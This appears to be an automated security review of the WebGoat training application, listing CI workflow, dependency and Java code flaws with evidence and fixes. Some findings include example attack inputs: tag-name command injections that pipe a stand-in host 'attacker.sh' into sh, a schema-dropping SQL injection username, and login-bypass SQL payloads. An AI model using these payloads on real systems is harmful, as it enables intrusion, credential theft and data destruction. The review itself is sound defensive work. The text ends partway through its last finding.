
## .github/workflows/build.yml

## Review of `.github/workflows/build.yml`

### [MEDIUM] Workflow executes attacker-controlled code from pull requests while the `GITHUB_TOKEN` keeps default (write-capable) permissions
- **File**: `.github/workflows/build.yml:3`
- **CWE**: CWE-250
- **Evidence**:
```yaml
on:
    pull_request:
        paths-ignore:
            - '.txt'
            - 'LICENSE'
            - 'docs/**'
        branches: [ main ]
...
jobs:
    pre-commit:
        steps:
              -   uses: actions/checkout@v7
              -   name: Setup Java
                  uses: ./.github/actions/java-setup
              -   name: Pre-commit checks
                  uses: pre-commit/action@v3.0.1
```
- **Explanation**: The workflow is triggered on `pull_request` and then executes code that comes straight out of the attacker-supplied pull request head:
  * `uses: ./.github/actions/java-setup` is a *local* action — the path is resolved inside the checked-out working tree, so a PR can simply replace `.github/actions/java-setup/action.yml` with arbitrary shell/JS steps and they will run in both jobs.
  * `pre-commit/action@v3.0.1` executes the hooks declared in the PR's `.pre-commit-config.yaml`, i.e. any `repo:`/`language: system` hook the attacker adds, including `language: script` with an inline payload.
  No `permissions:` block is declared anywhere in the file, so the job inherits the repository/organization default `GITHUB_TOKEN` scope. In repositories where the default is `contents: write` / `actions: write` (the historical default for non-fork PRs, and a common org setting), a contributor who can open a PR from a branch in the same repository (or a compromised maintainer branch) gets a code-execution primitive with a write-scoped token: the injected step can push commits to `main`, modify workflow files, publish releases, or tamper with artifacts. The fix is to pin `permissions: { contents: read }` at the workflow/job level (and to avoid running PR-controlled local actions/hooks with any privileged token), or to gate the PR build behind `pull_request_target`-safe separation.

### [MEDIUM] Third-party actions referenced through mutable tags instead of immutable commit SHAs
- **File**: `.github/workflows/build.yml:29`
- **CWE**: CWE-829
- **Evidence**:
```yaml
              -   name: Pre-commit checks
                  uses: pre-commit/action@v3.0.1
              -   name: pre-commit-c-lite
                  uses: pre-commit-ci/lite-action@v1.2.0
                  if: always()
```
- **Explanation**: `pre-commit/action` and `pre-commit-ci/lite-action` are third-party actions that are pinned only to a movable version tag. A tag is a mutable Git reference that the upstream owner (or anyone who compromises the upstream repository/tag) can re-point at a new commit at any time. Because these actions run with the workflow's token and on a runner that has the repository checked out, a hijacked tag results in arbitrary code execution in CI (token exfiltration, artifact tampering, cache poisoning). Pinning to a full commit SHA (with the tag kept only as a comment) removes this risk. The `if: always()` on the lite step additionally guarantees the third-party action executes even when earlier steps failed, widening the window in which a malicious payload runs.

### [LOW] Maven dependency cache is shared with untrusted pull-request builds
- **File**: `.github/workflows/build.yml:43`
- **CWE**: CWE-349
- **Evidence**:
```yaml
              -   name: Set up JDK
                  uses: ./.github/actions/java-setup
                  with:
                      cache: 'maven'
```
- **Explanation**: `cache: 'maven'` makes the setup-java action restore/save the `~/.m2/repository` cache. The cache is restored from the default branch scope, so a PR build consumes artifacts produced by trusted builds, and any artifact the PR build writes back is stored under the PR ref. If the cache key derivation or the `~/.m2` contents are influenced by PR-controlled files (e.g. modified `pom.xml`, a malicious `settings.xml`, or a tampered `maven-metadata`/`.lastUpdated` file), the poisoned cache entry can be picked up by later builds that resolve the same dependency coordinates, leading to execution of attacker-supplied code during the build. Restricting the cache to trusted refs only (and verifying artifact checksums / using `dependency:go-offline` with pinned checksums) mitigates this.

## .github/workflows/release.yml

### [HIGH] Shell command injection via unsanitized tag name (`github.ref_name`)
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
        - name: Build with Maven
          run: |
            mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
            mvn --no-transfer-progress install -DskipTests
```
- **Explanation**: The workflow is triggered by a tag push (`tags: - v*`), and the tag name is interpolated directly into a `run:` block. Git ref names permit `$`, `(`, `)`, backticks, `;`, `"` and `|` (only spaces, `~ ^ : ? * [ \` and control characters are forbidden), so a tag such as `v1.0$(curl attacker.sh|sh)` or `v1.0"; curl attacker.sh|sh; echo "` is a valid ref. Because the expression is substituted into the script *before* the shell parses it, the injected content is executed by the runner with the job's credentials (`contents: write`, plus `DOCKERHUB_USERNAME`/`DOCKERHUB_TOKEN` available to later steps and the persisted `GITHUB_TOKEN` from `actions/checkout`). An attacker who can create/push a tag (developer with write access, a compromised account, or a token with `contents: write`) can achieve arbitrary command execution in the release job and exfiltrate the Docker Hub credentials, tamper with the published artifacts, or push malicious images to `webgoat/webgoat:latest`. The same tainted value is re-used unquoted at line 30 (`-DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}`), allowing additional argument injection into Maven. The value must be passed through an environment variable (`env:`) and quoted, e.g. `echo "WEBGOAT_TAG_VERSION=$TAG" >> "$GITHUB_ENV"` with `TAG: ${{ github.ref_name }}`, and referenced as `"$WEBGOAT_MAVEN_VERSION"`.

### [MEDIUM] Third-party GitHub Actions pinned to mutable tags instead of commit SHAs
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-829
- **Evidence**:
```
        - name: "Create release"
          uses: softprops/action-gh-release@v3
...
        - name: "Push the changes to new branch"
          uses: devops-infra/action-commit-push@v1.5.0
...
        - name: Create PR
          uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: `softprops/action-gh-release` and the two `devops-infra/*` actions are external, non-first-party actions referenced by a movable version tag rather than an immutable commit SHA. The owner of those repositories (or anyone who compromises them) can re-point the `v3` / `v1.5.0` / `v1.4.0` tags at malicious code; the workflow then executes that code with `contents: write`, `pull-requests: write` and the Docker Hub secrets, letting an attacker publish fake releases, push arbitrary commits to `main`, or steal the registry credentials. Pinning to full commit SHAs (and keeping Dependabot/Renovate to bump them) removes this supply-chain risk.

### [MEDIUM] Tainted tag name injected into commit message / PR title of a third-party action
- **File**: `.github/workflows/release.yml:117`
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Push the changes to new branch"
          uses: devops-infra/action-commit-push@v1.5.0
          with:
              github_token: "${{ secrets.GITHUB_TOKEN }}"
              add_timestamp: true
              commit_message: "chore: back to snapshot after ${{ github.ref_name }}"
...
        - name: Create PR
          uses: devops-infra/action-pull-request@v1.4.0
          with:
              github_token: "${{ secrets.GITHUB_TOKEN }}"
              title: "chore: back to snapshot after ${{ github.ref_name }}"
```
- **Explanation**: The attacker-controlled tag name is embedded in inputs that these community actions typically interpolate into shell commands (e.g. `git commit -m "$COMMIT_MESSAGE"`). A tag containing `$(...)`/backticks/quotes can therefore break out of the intended argument and execute arbitrary commands in the `new_version` job, which holds `contents: write` and `pull-requests: write` on the `WebGoat/WebGoat` repository. The value should be sanitized (strip characters outside `[A-Za-z0-9._-]`) or passed via an environment variable before being used.

## Dockerfile

### [LOW] Excessive JVM `--add-opens` flags disable Java module encapsulation
- **File**: `Dockerfile:25-35`
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```
    "--add-opens", "java.base/java.lang.reflect=ALL-UNNAMED",
    "--add-opens", "java.base/java.text=ALL-UNNAMED",
    "--add-opens", "java.desktop/java.beans=ALL-UNNAMED",
    "--add-opens", "java.desktop/java.awt.font=ALL-UNNAMED",
    "--add-opens", "java.base/sun.nio.ch=ALL-UNNAMED",
    "--add-opens", "java.base/java.io=ALL-UNNAMED",
    "--add-opens", "java.base/java.util=ALL-UNNAMED",
```
- **Explanation**: These flags open `java.base/java.lang`, `java.lang.reflect`, `java.util`, `java.io`, `sun.nio.ch`, `java.desktop/java.beans` and `java.awt.font` to deep reflection for any code running in the JVM, effectively disabling the Java Platform Module System encapsulation boundary. Any code path that reaches a deserialization sink or an expression-evaluation/bytecode-manipulation sink (which WebGoat's lessons intentionally provide) can then use `setAccessible(true)` on private JDK internals and `sun.nio.ch`/`java.io` to bypass the access controls that would otherwise block gadget-chain construction (e.g. `java.util` collections, `java.lang.reflect` invocation of arbitrary methods, `java.beans` Introspector/property manipulation). The impact is that the container's runtime hardening provides no defence-in-depth: exploitation of an in-container RCE is not constrained by module boundaries, and the flags also permit reflective access to internal JDK APIs that may be used to bypass security manager-era checks or to tamper with file/network internals. The flags should be narrowed to only the specific packages strictly required by the application (and ideally removed entirely, or the app moved to `--illegal-access=deny` semantics) so that a vulnerable lesson path cannot be leveraged for unrestricted reflective abuse.

## pom.xml

### [HIGH] Outdated XStream 1.4.5 on the runtime classpath — known deserialization RCE/file-write vulnerabilities
- **File**: `pom.xml:112` (version property) and `pom.xml:333-336` (compile-scope dependency)
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```xml
    <xstream.version>1.4.5</xstream.version>
...
    <dependency>
      <groupId>com.thoughtworks.xstream</groupId>
      <artifactId>xstream</artifactId>
    </dependency>
```
- **Explanation**: The project pins `com.thoughtworks.xstream:xstream` to 1.4.5 (released 2013) and includes it in the default (compile/runtime) dependency set, so it is shipped inside the executable Spring Boot jar. XStream versions prior to 1.4.18 are affected by a long series of published CVEs (CVE-2021-39139, CVE-2021-39140, CVE-2021-39141, CVE-2021-39144, CVE-2021-39146–39154, CVE-2021-43859, CVE-2022-41966) that allow remote code execution, arbitrary file creation/overwrite and denial of service simply by feeding a crafted XML payload to `XStream.fromXML()` — no authentication or special privileges required. Because XStream is deserializing attacker-controllable XML in this web application (the "insecure deserialization" lesson path), any endpoint that feeds request bodies into an `XStream` instance allows an unauthenticated/remote attacker to reach `Runtime.exec()`/arbitrary file write on the server, i.e. full RCE on the WebGoat host. Even for the intentionally vulnerable lesson, shipping a version with public, trivially weaponized RCE payloads rather than a pinned, isolated/allow-listed configuration means the whole application (not just the lesson) is remotely compromisable. The dependency should be upgraded to a current release (1.4.21+) and the deserialization type set explicitly allow-listed (`XStream.setupDefaultSecurity` + `allowTypes`) so that only the lesson types can be instantiated.

### [MEDIUM] Unmaintained jjwt 0.9.1 permits parsing of unsigned ("alg":"none") JWTs
- **File**: `pom.xml:80` (version property) and `pom.xml:345-348` (compile-scope dependency)
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```xml
    <jjwt.version>0.9.1</jjwt.version>
...
    <dependency>
      <groupId>io.jsonwebtoken</groupId>
      <artifactId>jjwt</artifactId>
    </dependency>
```
- **Explanation**: `io.jsonwebtoken:jjwt` 0.9.1 is the last release of the 0.9.x line (2018) and is no longer maintained; the `none` (unsigned) algorithm handling was only hardened in later 0.10+/0.11+ releases. With 0.9.1, `JwtParser.parseClaimsJwt()`/`parse()` will accept a token whose header declares `"alg":"none"` when no signing key is supplied, so a token can be forged without possessing the signing secret. Any lesson or code path that parses a JWT without explicitly rejecting the `none` algorithm therefore allows an attacker to mint arbitrary claims (e.g. `sub`, roles) and bypass token-based authentication/authorization. Upgrade to `io.jsonwebtoken:jjwt-api`/`jjwt-impl` 0.12.x and explicitly pin the expected algorithm (e.g. `parserBuilder().sig().algorithm(RS256)` / `require(...)`) rather than relying on the legacy `jjwt` artifact.

### [LOW] Dependency vulnerability scanning is opt-in and only fails on CVSS ≥ 7
- **File**: `pom.xml:832-861`
- **CWE**: CWE-1395 (Dependency on Vulnerable Third-Party Component) / CWE-1357 (Reliance on Insufficiently Trustworthy Component)
- **Evidence**:
```xml
      <profile>
        <id>owasp</id>
        <activation>
          <activeByDefault>false</activeByDefault>
        </activation>
        ...
              <configuration>
                <failBuildOnCVSS>7</failBuildOnCVSS>
```
- **Explanation**: The OWASP dependency-check scan that would flag vulnerable third-party components (such as the XStream and jjwt versions above) lives in a non-default profile (`-P owasp`) and is therefore never executed in a normal `mvn verify`/CI build unless explicitly enabled. Even when enabled, the build only fails for CVSS ≥ 7, so medium-severity (4.0–6.9) advisories — including several of the XStream/JJWT issues — pass silently. A build pipeline that never checks dependency CVEs lets known-vulnerable libraries such as XStream 1.4.5 reach production. The scan should be bound to the default build (or to the CI workflow) and the threshold lowered so that medium-severity findings also break the build.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] Insecure deserialization of untrusted data triggers arbitrary OS command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```java
  private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();
    ...
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class implements a custom `readObject()` that executes attacker-controlled data during deserialization. Any code path that deserializes a `VulnerableTaskHolder` from an untrusted source (uploaded object file, HTTP request body, session store, message queue, cached object) will call `defaultReadObject()` and then reach `Runtime.getRuntime().exec(taskAction)` with the `taskAction` string taken directly from the serialized stream. The attacker fully controls the serialized byte stream, so they control both `taskAction` and `requestedExecutionTime`. The "outdated" guard is trivially defeated by setting `requestedExecutionTime` to a timestamp within the current 10-minute window (the field is attacker-supplied, not server-assigned at deserialization time). The only remaining filter is that `taskAction` must start with `sleep` or `ping` and be shorter than 22 characters — this is a blacklist, not a whitelist, and can be bypassed with payloads such as `ping -c1 127.0.0.1` or `sleep 1;...` style argument injection (e.g. `ping` options that write files, or `sleep` with a crafted argument), and in any case gives the attacker code execution as the web application's OS user. Even without a bypass, the mere fact that deserialization executes a process is a remote code execution primitive (classic "deserialization → RCE" gadget chain), potentially allowing file writes, network access, or further exploitation. Impact: full remote compromise of the server process.

### [HIGH] OS command injection via unsanitized deserialized field passed to Runtime.exec
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:63`
- **CWE**: CWE-78
- **Evidence**:
```java
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
        BufferedReader in = new BufferedReader(new InputStreamReader(p.getInputStream()));
```
- **Explanation**: The command string is taken from the untrusted serialized payload and passed verbatim to `Runtime.exec(String)`. The validation is a weak prefix/length blacklist rather than an allow-list of permitted values, so it does not constrain what arguments are actually executed. Because `Runtime.exec(String)` tokenizes on whitespace (no shell metacharacter interpretation), the attacker is limited to the two allowed program names, but can still supply arbitrary flags/arguments (e.g. `ping` with options that write output to a file, `sleep` with an oversized/invalid value causing resource abuse), and the command's stdout is echoed into the application log, creating a log-injection/data-exfiltration channel. Combined with the deserialization flaw, this is the execution sink of the RCE chain and should be removed entirely rather than "validated".

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

### [MEDIUM] Unvalidated template name used to load arbitrary classpath resources (path traversal / arbitrary file inclusion)
- **File**: `src/main/java/org/owasp/webgoat/container/MvcConfiguration.java:86`
- **CWE**: CWE-22
- **Evidence**:
```java
  @Bean
  public ITemplateResolver lessonThymeleafTemplateResolver(ResourceLoader resourceLoader) {
    var resolver =
        new FileTemplateResolver() {
          @Override
          protected ITemplateResource computeTemplateResource(
              IEngineConfiguration configuration,
              String ownerTemplate,
              String template,
              String resourceName,
              String characterEncoding,
              Map<String, Object> templateResolutionAttributes) {
            try (var is =
                resourceLoader.getResource("classpath:" + resourceName).getInputStream()) {
              return new StringTemplateResource(
                  new String(is.readAllBytes(), StandardCharsets.UTF_8));
            } catch (IOException e) {
              return null;
            }
          }
        };
    resolver.setOrder(1);
    return resolver;
  }
```
- **Explanation**: The resolver takes the raw template name (`resourceName`, i.e. the value used in `th:include` / `th:replace` / `th:insert` inside lesson templates) and concatenates it directly into a `classpath:` resource location with no validation, canonicalisation or allow-list check. Any name that reaches this resolver is read from the classpath and returned as a live Thymeleaf template, so a template name containing traversal sequences (e.g. `../../application.properties`, `../../webgoat/templates/...`) or simply an unrelated classpath path will be resolved and rendered into the HTTP response. This turns any user-influenced template reference (lesson templates that build `th:include` targets from request parameters, lesson names, or other attacker-controllable data) into an arbitrary classpath file disclosure primitive, and the retrieved content is then processed as a template rather than as inert text. The impact is amplified by the same configuration class enabling the SpringEL compiler (`engine.setEnableSpringELCompiler(true)` at line 141), which evaluates SpEL expressions found in the loaded template, so a resolved template containing expression syntax is evaluated with full Spring EL power (including type references / static method invocation) instead of being escaped. The fix is to restrict the resolver to a known prefix (e.g. only names matching `lessons/[^/]+/templates/.*`) and to reject any name containing `..` or absolute/parent path segments before resolving it.

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] CSRF protection disabled for all state-changing requests
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```java
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF token validation is turned off for the entire application while session-based cookie authentication (JSESSIONID) is used. Any authenticated user who visits an attacker-controlled page will have their browser silently issue requests to WebGoat with their session cookie attached. This allows an attacker to perform actions on the victim's behalf (changing account settings, submitting lesson answers, invoking administrative/lesson endpoints, etc.). The fix is to keep CSRF enabled (Spring Security's default `CookieCsrfTokenRepository` works with the Thymeleaf/JS front-ends) and only exempting truly token-less endpoints such as the mail receiver.

### [HIGH] Plaintext password storage via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-99`
- **CWE**: CWE-256
- **Evidence**:
```java
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing at all — passwords are persisted and compared in clear text. Any read access to the user store (SQL injection in another lesson, a leaked backup, an exposed `/actuator/heapdump`, or a compromised DB) instantly yields every user's plaintext credential, which can be reused against other systems where users reuse passwords. Passwords should be stored with a slow, salted adaptive hash such as `BCryptPasswordEncoder`/`Argon2PasswordEncoder`.

### [HIGH] All Spring Boot Actuator endpoints exposed to anonymous users
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:35-46`
- **CWE**: CWE-200
- **Evidence**:
```java
                  auth.requestMatchers(
                          "/favicon.ico",
                          "/css/**",
                          "/images/**",
                          "/js/**",
                          "/fonts/**",
                          "/plugins/**",
                          "/proxy.pac",
                          "/registration",
                          "/register.mvc",
                          "/actuator/**")
                      .permitAll()
```
- **Explanation**: The wildcard `/actuator/**` rule grants anonymous access to every actuator endpoint that is enabled, not just a health probe. Actuator commonly exposes `/actuator/env`, `/actuator/configprops`, `/actuator/beans`, `/actuator/mappings`, `/actuator/heapdump` and `/actuator/threaddump`, which disclose configuration properties, database credentials, secret keys, internal route mappings and full in-memory heap contents (including session data and user records). An unauthenticated attacker can simply request these paths to harvest secrets and internal application details. The rule should be narrowed to the specific non-sensitive endpoints required (e.g. `/actuator/health`) and the rest restricted to authenticated administrators.

### [MEDIUM] Security response headers disabled (clickjacking / content sniffing / CSP)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```java
          .headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers filter removes Spring Security's default `X-Frame-Options: DENY`, `X-Content-Type-Options: nosniff`, `Cache-Control` on protected responses, and the HSTS/`Referrer-Policy` defaults. Without `X-Frame-Options` (or a CSP `frame-ancestors`) the application can be framed by a malicious site, enabling clickjacking attacks against the authenticated UI — particularly damaging here because the app contains administrative and lesson-management screens. Without `X-Content-Type-Options` the browser may MIME-sniff responses and execute injected content as script. Headers should be configured explicitly rather than disabled.

### [LOW] Unauthenticated write access to the mail endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50-51`
- **CWE**: CWE-306
- **Evidence**:
```java
                  .requestMatchers(HttpMethod.POST, "/mail")
                      .permitAll()
```
- **Explanation**: The `POST /mail` receiver is reachable without any authentication or shared secret. Any internet user can POST arbitrary messages into the mailbox subsystem; if the recipient is taken from the request body/parameters, an attacker can inject forged mail into any user's mailbox (phishing content, lesson-manipulation payloads, or storage-abuse/DoS by flooding the mailbox). The endpoint should at minimum require a per-instance shared token/API key that the internal `RestTemplate` caller supplies, and should derive the recipient from the authenticated session rather than from client input.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Missing authorization on `DELETE /mail` wipes every user's mailbox
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-862 (Missing Authorization) / CWE-284 (Improper Access Control)
- **Evidence**:
```java
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The delete handler operates on the whole `mailboxRepository` table and never consults the `Authentication` principal (note that the two read handlers do derive `username` from `authentication`, so the omission here is deliberate/oversight). Any authenticated user — or, depending on the Spring Security filter chain, potentially an unauthenticated request — can issue `DELETE /mail` and irreversibly destroy every user's stored mail, including mail that other lessons rely on (e.g. WebWolf confirmation links, lesson state). This is a denial-of-service / cross-user data destruction with no ownership check. The fix is to scope the deletion to the authenticated recipient, e.g. `mailboxRepository.deleteByRecipient(username)`.

### [MEDIUM] `POST /mail` allows forging mail for arbitrary recipients (recipient/sender spoofing)
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-284 (Improper Access Control) / CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```java
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The entire `Email` object is bound from the untrusted request body and persisted without validating that the caller is the sender or that the recipient is legitimate. The client fully controls `recipient` (the field the read path filters on via `findByRecipientOrderByTimeDesc(username)`) and the sender/from address. Consequently any user can inject forged messages into another user's mailbox — including messages that impersonate the server/admin or another user and that carry attacker-chosen content and links. In a lesson environment where the mailbox is used to deliver confirmation/reset-style links, this enables phishing and workflow spoofing against other users. The handler should derive the sender from `authentication.getName()` and restrict/validate the recipient rather than trusting the body.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection via unvalidated username in dynamic DDL
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
    private void createLessonsForUser(WebGoatUser webGoatUser) {
      jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
      flywayLessons.apply(webGoatUser.getUsername()).migrate();
    }
```
- **Explanation**: The username is concatenated directly into a DDL statement executed through `JdbcTemplate.execute()`. The username originates from user-supplied registration data (`addUser(String username, String password)`), and no sanitization/escaping or allow-list validation of the username is performed before it is embedded in the statement. A user registering with a username such as `x" ; DROP SCHEMA public CASCADE; --` terminates the quoted identifier and injects arbitrary SQL, which is executed with the application's database privileges (the statement even requests `authorization dba`). This allows schema/table manipulation, data destruction, or data exfiltration via injected DDL/DML. The same tainted value is also passed to `flywayLessons.apply(...)`, where it is used as the target schema for migrations, giving the attacker control over which schema is populated/overwritten. Fix: validate the username against a strict allow-list pattern (e.g. `^[a-zA-Z0-9_]+$`) and/or use a parameterized/quoted identifier mechanism instead of string concatenation.

### [MEDIUM] User passwords stored in cleartext (NoOp password encoding)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256 / CWE-522
- **Evidence**:
```java
    public void resetPassword(String username, String newPassword) {
      WebGoatUser existing = userRepository.findByUsername(username);
      if (existing == null) {
        throw new UsernameNotFoundException("User not found: " + username);
      }
      userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
    }
```
- **Explanation**: The plain-text password is persisted verbatim (the Javadoc confirms `NoOpPasswordEncoder` is used), so the database stores recoverable credentials for every account, including the ones set through the reset flow. Any read access to the database (SQL injection as above, backup leak, misconfigured DB access, or an attacker reaching the H2 console) immediately yields every user's password, enabling account takeover and credential-stuffing reuse against other systems. Passwords should be stored with a one-way adaptive hash (bcrypt/argon2/PBKDF2) with a per-user salt.

### [LOW] Username disclosed in exception message (information exposure)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:97`
- **CWE**: CWE-209
- **Evidence**:
```java
        throw new UsernameNotFoundException("User not found: " + username);
```
- **Explanation**: The failing username is echoed back in the exception message. If this exception surfaces to the client (e.g. through a global error handler or the registration/reset endpoint), it confirms account existence and reflects attacker-controlled input, aiding enumeration and, if ever rendered as HTML, potential reflected XSS. The message should be generic and the input should be logged server-side only.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Account verification ignores the target userId and validates against a single shared credential set (broken authentication / IDOR)
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
}
```
- **Explanation**: The `userId` parameter is accepted but never used for the lookup — every comparison is made against `secQuestionStore.get(verifyUserId)`, i.e. the single hard-coded user `1223445`. Consequently one credential set (the answers to that one user's security questions) is valid for *every* account in the system: an attacker who recovers those two answers can call `verifyAccount(<anyUserId>, answers)` and obtain `true` for any user, taking over arbitrary accounts. This is a classic broken-access-control / improper-authentication flaw (the verification factor is not bound to the principal being authenticated). The fix is to look up the stored questions/answers for the supplied `userId` (`secQuestionStore.get(userId)`) and to fail closed when no record exists for that user.

### [MEDIUM] Hard-coded security-question credentials stored in cleartext in the source
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-256 (Plaintext Storage of a Password)
- **Evidence**:
```java
private static final Integer verifyUserId = 1223445;
private static final Map<String, String> userSecQuestions = new HashMap<>();

static {
  userSecQuestions.put("secQuestion0", "Dr. Watson");
  userSecQuestions.put("secQuestion1", "Baker Street");
}

private static final Map<Integer, Map<String, String>> secQuestionStore = new HashMap<>();

static {
  secQuestionStore.put(verifyUserId, userSecQuestions);
}
```
- **Explanation**: The verification secrets are embedded verbatim in the application artifact (and are trivially guessable public knowledge — Sherlock Holmes' address and companion). Anyone with access to the JAR/class files, a decompiler, or simply knowledge of the well-known answers can satisfy `verifyAccount()` for any user, as described above. Secrets used for authentication must not be compiled into the binary; they belong in a datastore with salted, one-way hashing.

### [MEDIUM] Verification oracle leaks correctness of submitted answers to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:32`
- **CWE**: CWE-203 (Observable Discrepancy) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```java
public boolean didUserLikelylCheat(HashMap<String, String> submittedAnswers) {
    boolean likely = false;

    if (submittedAnswers.size() == secQuestionStore.get(verifyUserId).size()) {
      likely = true;
    }

    if ((submittedAnswers.containsKey("secQuestion0")
            && submittedAnswers
                .get("secQuestion0")
                .equals(secQuestionStore.get(verifyUserId).get("secQuestion0")))
        && (submittedAnswers.containsKey("secQuestion1")
            && submittedAnswers
                .get("secQuestion1")
                .equals(secQuestionStore.get(verifyUserId).get("secQuestion1")))) {
      likely = true;
    } else {
      likely = false;
    }

    return likely;
}
```
- **Explanation**: This method returns a distinguishable boolean depending on whether the submitted answers exactly match the stored ones, and it is described as being used "to aid feedback in the attack process". If any of this result is surfaced to the client (directly, or via a differing response code/message), it becomes an oracle that confirms correct answers, allowing an attacker to brute-force or confirm guesses for the shared credential set that, per the finding above, authenticates every account. Verification responses should be uniform and must not disclose partial or full correctness of the secret.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection via string concatenation in login query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
        ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: The query is built by concatenating raw user input into the SQL string. Although `username_login` is constrained to the literal `"Larry"` by the check on line 39, `password_login` is never validated and is concatenated directly into the `password` predicate. An attacker can submit a password such as `' or '1'='1` (or `x' OR 1=1 -- `), which closes the quoted literal and injects arbitrary SQL, making the predicate always true and causing `resultSet.next()` to return a row. This yields `success(this).feedback("challenge.solved")` and discloses the challenge flag, i.e. a full authentication bypass. Because the injection point is inside a single-quoted literal, an attacker can also use UNION-based or time-based payloads (e.g. `' UNION SELECT ... --`) to extract arbitrary data from the database (other users' passwords, table contents) via boolean/time-based blind injection. The fix is to use a fully parameterized query with `?` placeholders and `PreparedStatement#setString` for both values.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [HIGH] RSA key generation uses randomly-selected small public exponents (e = 3, 5, 17, 257)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:40-45`
- **CWE**: CWE-326 (Inadequate Encryption Strength) / CWE-310 (Cryptographic Issues)
